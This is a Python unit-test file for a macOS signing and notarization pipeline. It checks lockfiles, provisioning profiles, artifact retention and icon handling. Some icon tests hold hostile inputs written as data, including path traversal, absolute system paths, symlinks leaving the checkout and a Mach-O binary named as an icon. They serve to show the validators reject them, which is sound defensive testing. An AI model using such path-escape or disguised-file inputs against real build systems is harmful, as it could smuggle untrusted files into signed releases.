                broker.build_openlabelr(source, work, broker.get_profile("openlabelr"), "1.2.3")

    def test_openlabelr_build_rejects_a_lock_that_moves_during_compilation(self) -> None:
        def fake_run(command, **kwargs):  # type: ignore[no-untyped-def]
            if command[:2] == ["cargo", "build"]:
                manifest = Path(command[command.index("--manifest-path") + 1])
                (manifest.parent / "Cargo.lock").write_bytes(b"version = 4\n")
            return subprocess.CompletedProcess(command, 0, "", "")

        with tempfile.TemporaryDirectory() as temporary:
            source = self._openlabelr_source(Path(temporary))
            work = Path(temporary) / "work"
            work.mkdir()
            with (
                mock.patch.object(broker, "require_tools"),
                mock.patch.object(broker, "run", side_effect=fake_run),
                self.assertRaisesRegex(broker.BrokerError, "changed during compilation"),
            ):
                broker.build_openlabelr(source, work, broker.get_profile("openlabelr"), "1.2.3")

    def test_openlabelr_build_rejects_a_foreign_bundle_identifier(self) -> None:
        def fake_run(command, **kwargs):  # type: ignore[no-untyped-def]
            if command[:2] == ["cargo", "build"]:
                target = Path(command[command.index("--target-dir") + 1])
                binary = target / "aarch64-apple-darwin" / "release" / "openlabelr"
                binary.parent.mkdir(parents=True)
                binary.write_bytes(b"main")
            if command[0] == "swiftc":
                Path(command[command.index("-o") + 1]).write_bytes(b"helper")
            stdout = "FoundationModels.framework" if command[0] == "otool" else ""
            return subprocess.CompletedProcess(command, 0, stdout, "")

        with tempfile.TemporaryDirectory() as temporary:
            source = self._openlabelr_source(Path(temporary))
            with (source / "assets" / "Info.plist").open("wb") as handle:
                plistlib.dump({"CFBundleIdentifier": "com.example.other"}, handle)
            work = Path(temporary) / "work"
            work.mkdir()
            with (
                mock.patch.object(broker, "require_tools"),
                mock.patch.object(broker, "find_xcode_developer_dir", return_value=Path("/x")),
                mock.patch.object(broker, "run", side_effect=fake_run),
                self.assertRaisesRegex(broker.BrokerError, "different bundle identifier"),
            ):
                broker.build_openlabelr(source, work, broker.get_profile("openlabelr"), "1.2.3")

    def test_openlabelr_declares_exactly_its_two_helpers_without_entitlements(self) -> None:
        profile = broker.get_profile("openlabelr")
        self.assertEqual(profile["build_adapter"], "openlabelr-cargo")
        self.assertEqual(profile["dependency_lock"], "locks/openlabelr-Cargo.lock")
        self.assertEqual(profile["team_id"], "G69Z5BNY97")
        self.assertEqual(
            {spec["path"]: spec["identifier"] for spec in profile["nested_executables"]},
            {
                "Contents/MacOS/openlabelr-apple": "app.openlabelr.apple",
                "Contents/MacOS/openlabelr-pdf": "app.openlabelr.pdf",
            },
        )
        self.assertEqual(set(broker.OPENLABELR_HELPERS), {spec["path"] for spec in profile["nested_executables"]})
        for relative in [profile["entitlements"]] + [s["entitlements"] for s in profile["nested_executables"]]:
            with broker.safe_profile_path(relative).open("rb") as handle:
                self.assertEqual(plistlib.load(handle), {})
        # The app's updater looks for these names and nothing else.
        self.assertEqual(
            [artifact["name"] for artifact in profile["artifacts"]],
            [
                "OpenLabelr-v{version}-macOS-arm64.zip",
                "OpenLabelr-v{version}-macOS-arm64.dmg",
                "OpenLabelr-{version}.dmg",
            ],
        )

    def test_openconnct_build_rejects_an_unreviewed_update_lock(self) -> None:
        with tempfile.TemporaryDirectory() as temporary:
            source = Path(temporary) / "source"
            (source / "Update").mkdir(parents=True)
            (source / "Makefile").write_text("build:\n\ttrue\n", encoding="utf-8")
            (source / "Update" / "Package.resolved").write_text(
                '{"pins": [], "version": 3}', encoding="utf-8"
            )
            work = Path(temporary) / "work"
            work.mkdir()
            with mock.patch.object(broker, "run", side_effect=AssertionError("must not build")):
                with self.assertRaises(broker.BrokerError):
                    broker.build_openconnct(
                        source, work, broker.get_profile("openconnct"), "1.2.3", "42"
                    )

    def test_openconnct_build_requires_the_committed_makefile(self) -> None:
        with tempfile.TemporaryDirectory() as temporary:
            source = Path(temporary) / "source"
            source.mkdir(parents=True)
            work = Path(temporary) / "work"
            work.mkdir()
            with mock.patch.object(broker, "run", side_effect=AssertionError("must not build")):
                with self.assertRaises(broker.BrokerError):
                    broker.build_openconnct(
                        source, work, broker.get_profile("openconnct"), "1.2.3", "42"
                    )


class HandoffRetentionTests(unittest.TestCase):
    """Intermediate artifacts must outlive the approval the sign job waits for.

    The sign job sits behind the macos-signing environment and pins its input
    by artifact ID, so it downloads exactly the bundle preflight validated and
    nothing else. GitHub holds a gated run for up to 30 days waiting for a
    human. When retention was two days, approving on the third day produced a
    run that had passed every check and then died on "None of the provided
    artifact IDs were found" -- the approval was honoured, the artifact was
    already swept, and there is no way to recover that run because the pinned
    ID can never exist again.
    """

    APPROVAL_WINDOW_DAYS = 30

    # The uploads that one job hands to another, by step name. The notarized
    # output is deliberately not here: nothing waits behind a gate to consume
    # it, request.sh collects it as soon as the run finishes.
    HANDOFF_STEPS = {
        "Upload untrusted unsigned bundle",
        "Upload immutable validated bundle",
    }

    def _uploads(self) -> dict[str, int]:
        workflow = (ROOT / ".github" / "workflows" / "notarize.yml").read_text(encoding="utf-8")
        found: dict[str, int] = {}
        for block in re.split(r"\n      - name: ", workflow)[1:]:
            step_name = block.splitlines()[0].strip()
            retention = re.search(r"retention-days:\s*(\d+)", block)
            if "upload-artifact@" in block and retention:
                found[step_name] = int(retention.group(1))
        return found

    def test_the_handoff_steps_are_still_the_ones_we_think(self) -> None:
        self.assertTrue(
            self.HANDOFF_STEPS <= set(self._uploads()),
            "an upload step was renamed, so the retention check below silently stopped covering it",
        )

    def test_every_handoff_artifact_survives_the_approval_window(self) -> None:
        uploads = self._uploads()
        for step in sorted(self.HANDOFF_STEPS):
            self.assertGreaterEqual(
                uploads[step],
                self.APPROVAL_WINDOW_DAYS,
                f"{step!r} can expire while the sign job waits for approval",
            )


class ProvisioningPolicyTests(unittest.TestCase):
    """A restricted entitlement without a provisioning profile is unshippable.

    macOS refuses to launch a binary that claims a restricted entitlement unless
    the bundle embeds a profile granting it, but nothing in the signing pipeline
    notices: codesign, notarization, stapling and Gatekeeper all pass. OpenLens
    v0.1.0 and v0.1.1 were published that way and could not be started on any
    Mac. These tests keep that class of release from being produced again.
    """

    UNRESTRICTED = {"com.apple.security.app-sandbox": True}
    RESTRICTED = {"com.apple.developer.system-extension.install": True}

    def setUp(self) -> None:
        # The policy reads the declared profile off disk, so these cases bring
        # their own file rather than depending on what the repository ships.
        self._temporary = tempfile.TemporaryDirectory()
        self.addCleanup(self._temporary.cleanup)
        root = Path(self._temporary.name)
        (root / "provisioning").mkdir()
        (root / "provisioning" / "demo.provisionprofile").write_bytes(b"envelope")
        patcher = mock.patch.object(
            broker, "safe_profile_path", side_effect=lambda relative: root / relative
        )
        self.safe_profile_path = patcher.start()
        self.addCleanup(patcher.stop)

    def base_profile(self, **overrides: object) -> dict:
        profile: dict = {
            "bundle_identifier": "com.example.Demo",
            "team_id": "ABCDE12345",
            "provisioning_profile": {"path": "provisioning/demo.provisionprofile"},
        }
        profile.update(overrides)
        return profile

    def assert_rejected(self, profile: dict, entitlements: dict) -> None:
        with self.assertRaises(broker.BrokerError):
            broker.validate_provisioning_policy("demo", profile, entitlements)

    def test_an_app_without_restricted_entitlements_needs_no_profile(self) -> None:
        broker.validate_provisioning_policy("demo", {}, self.UNRESTRICTED)

    def test_a_restricted_entitlement_requires_a_provisioning_profile(self) -> None:
        self.assert_rejected({}, self.RESTRICTED)

    def test_a_declared_profile_satisfies_the_requirement(self) -> None:
        broker.validate_provisioning_policy("demo", self.base_profile(), self.RESTRICTED)

    def test_every_restricted_entitlement_is_covered(self) -> None:
        for entitlement in sorted(broker.RESTRICTED_ENTITLEMENTS):
            with self.subTest(entitlement=entitlement):
                self.assert_rejected({}, {entitlement: True})

    def test_a_profile_without_a_team_is_rejected(self) -> None:
        profile = self.base_profile()
        del profile["team_id"]
        self.assert_rejected(profile, self.RESTRICTED)

    def test_a_profile_file_that_is_not_there_is_rejected(self) -> None:
        # Catching this when the profiles load means a missing file fails the
        # resolver, long before a signing job has touched any credential.
        profile = self.base_profile(provisioning_profile={"path": "provisioning/absent"})
        self.assert_rejected(profile, self.RESTRICTED)

    def test_a_malformed_profile_declaration_is_rejected(self) -> None:
        declarations = (
            {},
            {"path": "provisioning/demo.provisionprofile", "secret": "LEFTOVER"},
            "provisioning/demo.provisionprofile",
            [],
        )
        for declaration in declarations:
            with self.subTest(declaration=declaration):
                profile = self.base_profile(provisioning_profile=declaration)
                self.assert_rejected(profile, self.RESTRICTED)

    def test_a_nested_executable_cannot_claim_a_restricted_entitlement(self) -> None:
        # The broker embeds a profile into the application bundle only, so a
        # nested binary that needs one must be refused rather than shipped dead.
        entitlements = Path(self._temporary.name) / "nested.plist"
        with entitlements.open("wb") as handle:
            plistlib.dump(self.RESTRICTED, handle)
        profile = self.base_profile(
            nested_executables=[
                {"identifier": "com.example.Demo.Helper", "entitlements": "nested.plist"}
            ]
        )
        self.assert_rejected(profile, self.UNRESTRICTED)


class ShippedProvisioningTests(unittest.TestCase):
    """The rule above, applied to the profiles this broker actually signs."""

    def test_no_shipped_profile_claims_an_unprovisioned_entitlement(self) -> None:
        for name, profile in broker.load_profiles().items():
            with self.subTest(profile=name):
                with broker.safe_profile_path(profile["entitlements"]).open("rb") as handle:
                    entitlements = plistlib.load(handle)
                restricted = broker.restricted_entitlements(entitlements)
                if restricted:
                    self.assertIn(
                        "provisioning_profile",
                        profile,
                        f"{name} would be signed into an app macOS cannot launch",
                    )

    def test_openlens_carries_the_profile_its_camera_extension_needs(self) -> None:
        profile = broker.load_profiles()["openlens"]
        self.assertEqual(
            profile["provisioning_profile"],
            {"path": "provisioning/openlens.provisionprofile"},
        )
        self.assertTrue(broker.safe_profile_path("provisioning/openlens.provisionprofile").is_file())
        with broker.safe_profile_path(profile["entitlements"]).open("rb") as handle:
            entitlements = plistlib.load(handle)
        self.assertIn("com.apple.developer.system-extension.install", entitlements)
        # The signature has to name the same app and team as the profile, or
        # macOS will not pair the two and the entitlement stays unhonoured.
        self.assertEqual(
            entitlements.get("com.apple.application-identifier"),
            f"{profile['team_id']}.{profile['bundle_identifier']}",
        )
        self.assertEqual(entitlements.get("com.apple.developer.team-identifier"), profile["team_id"])


class ProvisioningEmbedTests(unittest.TestCase):
    """What the sign job accepts as a provisioning profile.

    These checks are kept independent of how the profile was obtained: a bug in
    the issuing code must not be able to put an unlaunchable bundle in a release.
    """

    TEAM = "ABCDE12345"
    ENTITLEMENTS = {"com.apple.developer.system-extension.install": True}
    CERTIFICATE = b"signing-certificate-der"

    def profile_contents(self, **overrides: object) -> dict:
        contents: dict = {
            "Name": "Developer ID Profile: com.example.Demo",
            "UUID": "11111111-2222-3333-4444-555555555555",
            "TeamIdentifier": [self.TEAM],
            "ProvisionsAllDevices": True,
            "ExpirationDate": broker.datetime.datetime.now() + broker.datetime.timedelta(days=30),
            "DeveloperCertificates": [self.CERTIFICATE],
            "Entitlements": {
                "com.apple.developer.system-extension.install": True,
                "com.apple.application-identifier": f"{self.TEAM}.com.example.Demo",
            },
        }
        contents.update(overrides)
        return contents

    def embed(self, contents: object, *, stored: bytes = b"envelope") -> dict:
        """Run the embed step against a synthetic profile and return its result."""
        app = Path(self.work) / "Demo.app"
        (app / "Contents").mkdir(parents=True, exist_ok=True)
        profile = {
            "bundle_identifier": "com.example.Demo",
            "provisioning_profile": {"path": "provisioning/demo.provisionprofile"},
        }

        def fake_run(command: list[str], **_: object) -> None:
            # Stand in for `security cms -D`, which needs a real CMS envelope.
            destination = Path(command[command.index("-o") + 1])
            with destination.open("wb") as handle:
                plistlib.dump(contents, handle)

        fingerprint = hashlib.sha1(self.CERTIFICATE).hexdigest().upper()
        with mock.patch.object(broker, "read_provisioning_profile", return_value=stored):
            with mock.patch.object(broker, "signing_certificate_hashes", return_value={fingerprint}):
                with mock.patch.object(broker, "run", side_effect=fake_run):
                    return broker.embed_provisioning_profile(
                        "demo",
                        app,
                        profile,
                        self.TEAM,
                        self.ENTITLEMENTS,
                        Path(self.work) / "keychain",
                        Path(self.work),
                    )

    def setUp(self) -> None:
        self._temporary = tempfile.TemporaryDirectory()
        self.work = self._temporary.name
        self.addCleanup(self._temporary.cleanup)

    def assert_rejected(self, contents: object, **kwargs: object) -> None:
        with self.assertRaises(broker.BrokerError):
            self.embed(contents, **kwargs)

    def test_a_profile_that_fits_is_embedded_where_macos_reads_it(self) -> None:
        result = self.embed(self.profile_contents())
        embedded = Path(self.work) / "Demo.app" / broker.PROVISIONING_PROFILE_PATH
        self.assertTrue(embedded.is_file())
        self.assertEqual(result["sha256"], broker.sha256_file(embedded))
        self.assertEqual(result["path"], "provisioning/demo.provisionprofile")

    def test_an_app_without_a_declared_profile_is_untouched(self) -> None:
        app = Path(self.work) / "Demo.app"
        (app / "Contents").mkdir(parents=True, exist_ok=True)
        self.assertIsNone(
            broker.embed_provisioning_profile(
                "demo",
                app,
                {"bundle_identifier": "x"},
                self.TEAM,
                {},
                Path(self.work) / "keychain",
                Path(self.work),
            )
        )
        self.assertFalse((app / broker.PROVISIONING_PROFILE_PATH).exists())

    def test_something_that_is_not_a_profile_is_reported(self) -> None:
        # A readable plist that is not a profile dictionary must not be signed
        # into the bundle as though it were one.
        self.assert_rejected([])

    def test_a_device_limited_profile_is_refused(self) -> None:
        # This is the trap: an Xcode team profile validates locally because the
        # developer's Mac is one of its provisioned devices, and fails everywhere
        # else. It must never reach a release.
        contents = self.profile_contents()
        del contents["ProvisionsAllDevices"]
        self.assert_rejected(contents)

    def test_a_profile_from_another_team_is_refused(self) -> None:
        self.assert_rejected(self.profile_contents(TeamIdentifier=["ZZZZZZZZZZ"]))

    def test_an_expired_profile_is_refused(self) -> None:
        expired = broker.datetime.datetime.now() - broker.datetime.timedelta(days=1)
        self.assert_rejected(self.profile_contents(ExpirationDate=expired))

    def test_a_profile_missing_the_entitlement_is_refused(self) -> None:
        self.assert_rejected(self.profile_contents(Entitlements={"other": True}))

    def test_a_profile_for_another_app_is_refused(self) -> None:
        contents = self.profile_contents()
        contents["Entitlements"]["com.apple.application-identifier"] = f"{self.TEAM}.com.other.App"
        self.assert_rejected(contents)

    def test_a_profile_that_omits_the_signing_certificate_is_refused(self) -> None:
        # Signing with a certificate the profile does not name fails at launch
        # exactly like shipping no profile at all.
        self.assert_rejected(self.profile_contents(DeveloperCertificates=[b"someone else"]))
        self.assert_rejected(self.profile_contents(DeveloperCertificates=[]))

    def test_a_bundle_that_already_carries_a_profile_is_refused(self) -> None:
        app = Path(self.work) / "Demo.app"
        (app / "Contents").mkdir(parents=True, exist_ok=True)
        (app / broker.PROVISIONING_PROFILE_PATH).write_bytes(b"planted")
        self.assert_rejected(self.profile_contents())


if __name__ == "__main__":
    unittest.main()


class VolumeIconStagingTests(unittest.TestCase):
    """The disk image is a signed artifact, so the icon copied into it is checked, not trusted."""

    def setUp(self) -> None:
        self.temporary = tempfile.TemporaryDirectory()
        self.addCleanup(self.temporary.cleanup)
        self.root = Path(self.temporary.name)
        self.app = self.root / "Demo.app"
        self.resources = self.app / "Contents" / "Resources"
        self.resources.mkdir(parents=True)
        self.staging = self.root / "staging"
        self.staging.mkdir()

    def test_icns_is_staged_as_the_volume_icon(self) -> None:
        (self.resources / "AppIcon.icns").write_bytes(b"icns" + b"\x00" * 32)

        self.assertTrue(broker.stage_volume_icon(self.app, self.staging))
        staged = self.staging / ".VolumeIcon.icns"
        self.assertTrue(staged.is_file())
        self.assertEqual(staged.read_bytes()[:4], b"icns")

    def test_a_bundle_without_an_icon_is_not_an_error(self) -> None:
        self.assertFalse(broker.stage_volume_icon(self.app, self.staging))
        self.assertFalse((self.staging / ".VolumeIcon.icns").exists())

    def test_macho_named_as_an_icon_is_rejected(self) -> None:
        (self.resources / "AppIcon.icns").write_bytes(BundleFixtureMixin.ARM64_MACHO)

        with self.assertRaises(broker.BrokerError):
            broker.stage_volume_icon(self.app, self.staging)
        self.assertFalse((self.staging / ".VolumeIcon.icns").exists())

    def test_a_file_that_is_not_an_icns_is_rejected(self) -> None:
        (self.resources / "AppIcon.icns").write_bytes(b"MZ" + b"\x00" * 32)

        with self.assertRaises(broker.BrokerError):
            broker.stage_volume_icon(self.app, self.staging)

    def test_a_symlinked_icon_is_rejected(self) -> None:
        target = self.root / "outside.icns"
        target.write_bytes(b"icns" + b"\x00" * 32)
        (self.resources / "AppIcon.icns").symlink_to(target)

        with self.assertRaises(broker.BrokerError):
            broker.stage_volume_icon(self.app, self.staging)


class SourceAppIconTests(unittest.TestCase):
    """`app_icon` names a file in an untrusted checkout, so every part of it is checked.

    The field is optional: a profile that omits it assembles exactly as before. A
    profile that declares one may only ever copy a small, real, regular `.icns`
    from inside the source checkout, under the name the shipped Info.plist asks
    for. Everything else fails the build job, long before the signing job exists.
    """

    ICNS = b"icns" + b"\x00" * 60

    def setUp(self) -> None:
        self.temporary = tempfile.TemporaryDirectory()
        self.addCleanup(self.temporary.cleanup)
        self.root = Path(self.temporary.name)
        self.source = self.root / "source"
        (self.source / "Resources").mkdir(parents=True)
        (self.source / "Resources" / "AppIcon.icns").write_bytes(self.ICNS)
        self.resources = self.root / "Demo.app" / "Contents" / "Resources"
        self.resources.mkdir(parents=True)

    def copy(self, declared: object = "Resources/AppIcon.icns", icon_file: object = "AppIcon") -> None:
        profile = {} if declared is None else {"app_icon": declared}
        info = {} if icon_file is None else {"CFBundleIconFile": icon_file}
        broker.copy_app_icon(self.source, self.resources, profile, info)

    def assert_rejected(self, **kwargs: object) -> None:
        with self.assertRaises(broker.BrokerError):
            self.copy(**kwargs)  # type: ignore[arg-type]
        self.assertEqual(sorted(self.resources.iterdir()), [])

    def test_the_declared_icon_is_copied_into_contents_resources(self) -> None:
        self.copy()
        copied = self.resources / "AppIcon.icns"
        self.assertTrue(copied.is_file())
        self.assertEqual(copied.read_bytes(), self.ICNS)

    def test_the_plist_may_name_the_icon_with_or_without_its_extension(self) -> None:
        # macOS accepts CFBundleIconFile either way, so the broker does too.
        self.copy(icon_file="AppIcon.icns")
        self.assertTrue((self.resources / "AppIcon.icns").is_file())

    def test_a_profile_without_the_field_copies_nothing(self) -> None:
        self.copy(declared=None, icon_file=None)
        self.assertEqual(sorted(self.resources.iterdir()), [])

    def test_a_traversal_is_rejected(self) -> None:
        (self.root / "outside.icns").write_bytes(self.ICNS)
        self.assert_rejected(declared="../outside.icns")

    def test_a_dot_component_is_rejected(self) -> None:
        self.assert_rejected(declared="Resources/./AppIcon.icns")

    def test_an_absolute_path_is_rejected(self) -> None:
        self.assert_rejected(declared=str(self.source / "Resources" / "AppIcon.icns"))

    def test_a_non_string_declaration_is_rejected(self) -> None:
        self.assert_rejected(declared=["Resources/AppIcon.icns"])

    def test_a_symlinked_icon_is_rejected(self) -> None:
        # The link points inside the checkout, so a containment check made after
        # resolving the path would accept it. The link itself is what is refused.
        (self.source / "Resources" / "Link.icns").symlink_to(self.source / "Resources" / "AppIcon.icns")
        self.assert_rejected(declared="Resources/Link.icns", icon_file="Link")

    def test_a_symlinked_parent_that_leaves_the_checkout_is_rejected(self) -> None:
        outside = self.root / "outside"
        outside.mkdir()
        (outside / "AppIcon.icns").write_bytes(self.ICNS)
        (self.source / "Elsewhere").symlink_to(outside, target_is_directory=True)
        self.assert_rejected(declared="Elsewhere/AppIcon.icns")

    def test_a_directory_is_rejected(self) -> None:
        (self.source / "Resources" / "Folder.icns").mkdir()
        self.assert_rejected(declared="Resources/Folder.icns", icon_file="Folder")

    def test_a_missing_file_is_rejected(self) -> None:
        self.assert_rejected(declared="Resources/Absent.icns", icon_file="Absent")

    def test_a_path_that_is_not_an_icns_is_rejected(self) -> None:
        (self.source / "Resources" / "AppIcon.png").write_bytes(self.ICNS)
        self.assert_rejected(declared="Resources/AppIcon.png", icon_file="AppIcon.png")

    def test_a_file_that_is_not_an_icns_is_rejected(self) -> None:
        # Named like an icon, Mach-O inside. Preflight would reject it too, but a
        # build that cannot succeed should not reach a signing job at all.
        (self.source / "Resources" / "AppIcon.icns").write_bytes(BundleFixtureMixin.ARM64_MACHO)
        self.assert_rejected()

    def test_an_oversize_icon_is_rejected(self) -> None:
        with (self.source / "Resources" / "AppIcon.icns").open("wb") as handle:
            handle.write(self.ICNS)
            handle.truncate(broker.APP_ICON_MAX_BYTES + 1)
        self.assert_rejected()

    def test_an_icon_the_plist_does_not_name_is_rejected(self) -> None:
        # Shipping an icon the bundle never references is a silent generic-icon
        # release, which is the failure this field exists to prevent.
        self.assert_rejected(icon_file="Different")

    def test_a_plist_without_an_icon_key_is_rejected(self) -> None:
        self.assert_rejected(icon_file=None)

    def test_the_declaration_is_validated_when_the_profiles_load(self) -> None:
        # A bad path must fail before any job has fetched source, not in the build.
        for declared in ("../outside.icns", "/etc/AppIcon.icns", "Resources/AppIcon.png", 7):
            with self.subTest(app_icon=declared), self.assertRaises(broker.BrokerError):
                broker.validate_app_icon_policy("demo", {"app_icon": declared})

    def test_every_profile_that_declares_an_icon_declares_a_safe_one(self) -> None:
        declared = {
            name: profile["app_icon"]
            for name, profile in broker.load_profiles().items()
            if "app_icon" in profile
        }
        self.assertEqual(
            declared,
            {
                "openlabelr": "assets/OpenLabelr.icns",
                "openwritr": "Resources/AppIcon.icns",
                "openzonr": "Resources/AppIcon.icns",
            },
        )
